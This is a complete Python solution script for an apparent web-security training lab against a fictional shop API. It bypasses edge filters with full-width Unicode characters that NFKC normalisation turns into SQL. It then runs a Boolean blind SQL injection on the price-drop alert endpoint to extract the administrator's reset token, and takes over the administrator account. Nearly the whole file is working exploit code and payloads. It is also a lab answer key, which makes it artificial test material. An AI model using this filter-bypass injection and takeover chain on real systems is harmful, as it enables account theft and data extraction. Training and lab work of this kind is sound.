#!/usr/bin/env python3
"""REST-VH-01: Price-drop alerts behind the edge rules. Complete solution script.

Recovers the administrator's reset token through the mobile API's price-drop alerts. The edge rules read the
raw body and the SKU check allows no ASCII punctuation, but both run before the SKU is NFKC-normalised: full-
width characters pass them and become quotes, spaces and SQL afterwards. The only answer is 201 or 404.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


ALERTS = "/api/v2/alerts/price-drop"
SKU = "AUD-10013"  # any released SKU


def fullwidth(text):
    """ASCII ! to ~ become U+FF01 to U+FF5E and a space becomes U+3000: NFKC maps them back."""
    return "".join("\u3000" if ch == " " else chr(ord(ch) + 0xFEE0) if "!" <= ch <= "~" else ch for ch in text)


def solve(shop, args):
    sign_in(shop, *LEARNER)
    key = api_key(shop)

    def alert(sku):
        body = json.dumps({"sku": sku}, ensure_ascii=False)  # raw UTF-8, as a phone keyboard sends it
        status, _, data, _ = call(shop, "POST", ALERTS, key, body, {"Content-Type": "application/json; charset=utf-8"})
        return status, data

    # 1. The defences: the edge blocks a quote in the raw body, an escaped quote fails the SKU check.
    print("quote in the body:", alert(SKU + "'")[0], "| \\u0027 escape:",
          call(shop, "POST", ALERTS, key, '{"sku": "AUD-10013\\u0027"}')[0], file=sys.stderr)
    # 2. Full-width characters pass both and are normalised afterwards.
    if alert(fullwidth(SKU))[0] != 201:
        raise Failed("a full-width SKU is not matched")
    if alert(fullwidth(f"{SKU}' AND '1'='1"))[0] != 201 or alert(fullwidth(f"{SKU}' AND '1'='2"))[0] != 404:
        raise Failed("the normalised SKU is not concatenated (201 for true, 404 for false)")

    # 3. A Boolean oracle on the token, read by binary search (about 120 requests).
    def oracle(pos, code):
        sql = f"{SKU}' AND ASCII(SUBSTRING((SELECT token FROM password_resets WHERE user_id=1),{pos},1))>{code} AND '1'='1"
        return alert(fullwidth(sql))[0] == 201

    token = bisect(oracle)
    take_over(shop, token)
    return f"reset token {token}; signed in as administrator"


if __name__ == "__main__":
    main(solve)
